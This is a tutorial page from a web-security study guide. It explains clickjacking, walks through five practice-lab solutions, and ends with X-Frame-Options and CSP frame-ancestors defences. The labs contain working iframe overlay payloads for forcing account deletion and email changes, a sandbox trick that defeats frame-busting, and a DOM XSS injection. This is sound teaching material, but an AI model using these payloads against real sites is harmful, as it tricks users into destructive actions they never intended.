[Home](../README.md) / [All topics](README.md) / Browser attacks

# Clickjacking

> **In plain words:** You think you are clicking one thing, but you are clicking something hidden.

A magician's trick for the web. You think you're clicking "Win a prize", but there's an invisible page on top, and you just pressed "Delete account". Ta-da!

**On this page:** [So, what is it?](#so-what-is-it) · [Impact: why should you care?](#impact-why-should-you-care) · [Labs](#labs) · [Clickbandit](#clickbandit) · [Mitigation: how do we fix it?](#mitigation-how-do-we-fix-it)

<details>
<summary><b>Jump to a lab (5)</b></summary>

1. [Basic clickjacking with CSRF token protection](#lab-basic-clickjacking-with-csrf-token-protection)
2. [Prefilled form](#lab-prefilled-form)
3. [Frame busting script](#lab-frame-busting-script)
4. [Combined with DOM XSS](#lab-combined-with-dom-xss)
5. [Several clicks](#lab-several-clicks)

</details>

## So, what is it?

The attacker loads a real site in an invisible frame and places it over a decoy page. The victim clicks "Win a prize" but really presses a button on the hidden site.

**Difference from CSRF:** clickjacking needs the victim to click. CSRF sends a complete request without that click.

## Impact: why should you care?

It's a trick for the eyes, but the damage is real:

- Accounts deleted or settings changed by the victim's own click.
- Unwanted purchases, likes, follows or permissions.
- Forms submitted with the attacker's values.
- It works even when the site uses CSRF tokens, because the real page sends the request.

## Labs

You'll spend most of your time moving a button by a few pixels. That's normal.

### Lab: Basic clickjacking with CSRF token protection

**Your goal:** Make the victim delete their account.

**The method:** Place the real page, almost invisible, over a decoy.

**Let's do it, step by step**

1. Log in and find the **Delete account** button.
2. Put this on the exploit server:

```html
<style>
iframe { position:relative; width:1500px; height:700px; opacity:0.1; z-index:2; }
div { position:absolute; top:535px; left:220px; z-index:1; }
</style>
<div>CLICK ME</div>
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/my-account"></iframe>
```

3. Adjust `top` and `left` until "CLICK ME" sits under the button.
4. Lower the opacity to hide the frame, then deliver it.

### Lab: Prefilled form

**Your goal:** Change the victim's email address with one click.

**The method:** The form accepts a value from the URL, so you fill it in and the victim only clicks **Update email**.

**Let's do it, step by step**

1. Use the basic template with `top:490px`.
2. Change the frame to:

```html
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/my-account?email=hacker@attacker-website.com"></iframe>
```

3. Align the button and deliver it.

### Lab: Frame busting script

**Your goal:** Do the same although the page refuses to be framed.

**The method:** The page's script tries to break out of the frame. The `sandbox` attribute stops the script but still allows the form.

**Let's do it, step by step**

1. Try the previous lab's page. The site breaks out of the frame.
2. Add `sandbox="allow-forms"`. Without `allow-top-navigation`, it can't escape:

```html
<iframe sandbox="allow-forms" src="https://YOUR-LAB-ID.web-security-academy.net/my-account?email=hacker@attacker-website.com"></iframe>
```

3. Align the button and deliver it.

These scripts may check that the page is the top window, make frames visible, block clicks on invisible frames or warn the user.

### Lab: Combined with DOM XSS

**Your goal:** Call `print()` with the victim's click.

**The method:** The feedback form has a DOM XSS flaw in the name, and the click submits it.

**Let's do it, step by step**

1. Use the template with `top:815px; left:40px`.
2. Change the frame to:

```html
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/feedback?name=<img src=1 onerror=print()>&email=hacker@attacker-website.com&subject=test&message=test#feedbackResult"></iframe>
```

3. Align the button with **Submit feedback** and deliver it.

### Lab: Several clicks

**Your goal:** Delete an account that asks "Are you sure?"

**The method:** Two decoys, one for each click.

**Let's do it, step by step**

1. Put this on the exploit server:

```html
<style>
iframe { position:relative; width:1000px; height:900px; opacity:0.1; z-index:2; }
.firstClick, .secondClick { position:absolute; top:515px; left:50px; z-index:1; }
.secondClick { top:315px; left:210px; }
</style>
<div class="firstClick">CLICK ME FIRST</div>
<div class="secondClick">CLICK ME NEXT</div>
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/my-account"></iframe>
```

2. Align the first with **Delete account** and the second with **Yes**.
3. Deliver it.

## Clickbandit

Burp's [Clickbandit](https://portswigger.net/burp/documentation/desktop/tools/clickbandit) records your clicks and builds the proof of concept for you.

## Mitigation: how do we fix it?

One header ends the magic show:

Frame busting scripts are not enough. Use response headers.

### X-Frame-Options

```http
X-Frame-Options: deny
X-Frame-Options: sameorigin
```

Choose one. An older `allow-from` option exists, but modern browsers do not support it.

### Content Security Policy

```http
Content-Security-Policy: frame-ancestors 'none';
Content-Security-Policy: frame-ancestors 'self';
Content-Security-Policy: frame-ancestors normal-website.com;
```

Choose one. `'none'` works like `deny`, and `'self'` is similar to `sameorigin`. Test the policy and use it as one of several layers.

---

### Before you go

Now you know how the trick works, so you can't be fooled. Next, who may read whose letters?

Previous: [Cross-site request forgery (CSRF)](23-csrf.md) | Next: [Cross-origin resource sharing (CORS)](25-cors.md)
